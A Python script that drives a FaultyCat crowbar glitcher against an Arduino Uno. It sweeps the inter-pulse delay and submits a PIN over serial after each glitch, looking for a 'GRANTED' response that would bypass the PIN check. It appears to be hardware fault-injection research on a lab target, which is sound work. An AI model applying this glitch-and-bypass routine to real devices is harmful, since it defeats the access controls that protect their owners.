#!/usr/bin/env python3
"""Edge search on the inter-pulse delay (d1) for the Uno.

Measured: d0=50, repeat=4, width=30 us -> d1<=34 resets; d1=50 is DENIED.
This script hammers d1 35..50 us with several trials per point, looking for a
GRANTED before the reset. Aborts if the FaultyCat stops answering.
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "src"))

import faultycat as fc  # noqa: E402
from faultycmd.core.framing import FrameTimeout  # noqa: E402


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--d1", default="35:50:1")
    ap.add_argument("--trials", type=int, default=5)
    ap.add_argument("--d0", type=int, default=50)
    ap.add_argument("--repeat", type=int, default=4)
    ap.add_argument("--width", type=int, default=30000)
    ap.add_argument("--out", default="runs/uno-d1-edge.jsonl")
    args = ap.parse_args()
    p = [int(x) for x in args.d1.split(":")]
    d1s = list(range(p[0], p[1] + 1, p[2])) if len(p) == 3 else [p[0]]

    cat = fc.connect()
    cat.uart.open(baud=9600)
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    total = len(d1s) * args.trials
    print(f"d1 edge: {total} intentos -> {out}", flush=True)
    n = 0
    try:
        with out.open("w") as fh:
            for d1 in d1s:
                for t in range(args.trials):
                    n += 1
                    cb = cat.crowbar
                    try:
                        cb.disarm()
                    except Exception:  # noqa: BLE001
                        pass
                    cb.trigger = fc.CrowbarTrigger.EXT_RISING
                    cb.output = fc.CrowbarOutput.HP
                    cb.delay_us = args.d0
                    cb.delay2_us = d1
                    cb.width_ns = args.width
                    cb.repeat = args.repeat
                    try:
                        cb.arm()
                        cb.fire()
                    except (FrameTimeout, ConnectionError, OSError) as exc:
                        print(f"[{n}] FaultyCat lost: {type(exc).__name__}: {exc}", flush=True)
                        raise SystemExit(2)
                    cat.uart.reset_input()
                    cat.uart.write(b"P0000\n")
                    try:
                        line = cat.uart.read_until(b"\n", timeout=1.5).decode(
                            "utf-8", "replace"
                        ).strip()
                    except Exception:  # noqa: BLE001
                        line = ""
                    try:
                        cb.disarm()
                    except Exception:  # noqa: BLE001
                        pass
                    if "GRANTED" in line:
                        result = "granted"
                    elif "DENIED" in line:
                        result = "locked"
                    elif "READY" in line or "BOOT" in line:
                        result = "reset"
                    elif not line:
                        result = "crash"
                    else:
                        result = "success"
                    rec = {"n": n, "d0": args.d0, "d1": d1, "repeat": args.repeat,
                           "width": args.width, "trial": t, "result": result,
                           "line": line[:40]}
                    fh.write(json.dumps(rec) + "\n")
                    fh.flush()
                    print(f"[{n}/{total}] d1={d1} t={t} -> {result} {line[:14]!r}", flush=True)
                    if result in ("granted", "success"):
                        print(f"BYPASS d1={d1} trial={t}", flush=True)
                        return
                    if result in ("reset", "crash"):
                        time.sleep(1.5)
                        cat.uart.reset_input()
    finally:
        try:
            cat.uart.close()
        except Exception:  # noqa: BLE001
            pass
        cat.close()


if __name__ == "__main__":
    main()
